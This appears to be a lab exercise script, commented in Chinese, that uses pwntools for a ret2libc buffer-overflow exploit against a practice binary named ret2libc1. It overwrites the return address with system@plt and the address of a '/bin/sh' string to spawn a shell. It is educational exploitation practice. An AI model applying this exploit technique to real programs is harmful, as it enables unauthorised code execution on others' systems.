# 实验2A - ret2libc1：调用动态链接库中的 system 函数并传入内置的 /bin/sh 字符串
from pwn import *

# 设置目标架构
context(arch='i386', os='linux', log_level='debug')

# 启动程序
sh = process('./ret2libc1')

# 刚才查到的地址
system_plt = 0x08048460
bin_sh = 0x08048720
offset = 112

# 构造 payload：
# 1. 填充 112 字节
# 2. ret 跳转到 system
# 3. system 的虚假返回地址（4字节占位，比如 0xdeadbeef）
# 4. system 的参数：/bin/sh 的地址
payload = flat([
    b'A' * offset,
    system_plt,
    0xdeadbeef,      # 这里的值无所谓，只要是个合法的地址即可，用于骗过 system 的 ret
    bin_sh
])

sh.sendline(payload)
sh.interactive()